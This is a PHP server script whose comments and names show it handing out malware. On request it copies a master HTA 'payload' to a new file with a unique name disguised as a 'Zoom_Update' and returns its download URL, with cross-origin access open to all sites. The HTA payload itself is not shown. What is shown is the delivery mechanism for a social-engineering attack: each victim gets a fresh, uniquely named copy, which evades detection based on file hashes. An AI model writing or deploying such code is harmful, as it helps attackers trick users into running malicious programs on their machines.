<?php
header('Content-Type: application/json');
header('Access-Control-Allow-Origin: *');

// DYNAMIC PATHS - Works on ANY server
$baseDir = __DIR__;
$payloadDir = $baseDir . DIRECTORY_SEPARATOR . 'payload';
$masterFile = $payloadDir . DIRECTORY_SEPARATOR . 'master.hta';

if ($_GET['route'] !== 'get-unique-payload') {
    echo json_encode(['error' => 'Invalid route']);
    exit;
}

// DEBUG: Check if master file exists
if (!file_exists($masterFile)) {
    http_response_code(404);
    echo json_encode([
        'error' => 'Master payload not found',
        'looking_at' => $masterFile,
        'current_dir' => $baseDir,
        'payload_dir_exists' => is_dir($payloadDir),
        'files_in_payload' => is_dir($payloadDir) ? scandir($payloadDir) : []
    ]);
    exit;
}

// Generate unique filename for Zoom context
$uniqueId = substr(md5(time() . rand()), 0, 8);
$timestamp = date('His');
$uniqueFilename = "Zoom_Update_{$uniqueId}_{$timestamp}.hta";
$uniquePath = $payloadDir . DIRECTORY_SEPARATOR . $uniqueFilename;

// Copy master to unique file
if (copy($masterFile, $uniquePath)) {
    echo json_encode([
        'filename' => $uniqueFilename,
        'url' => '/payload/' . $uniqueFilename
    ]);
} else {
    http_response_code(500);
    echo json_encode(['error' => 'Failed to copy payload file']);
}
?>
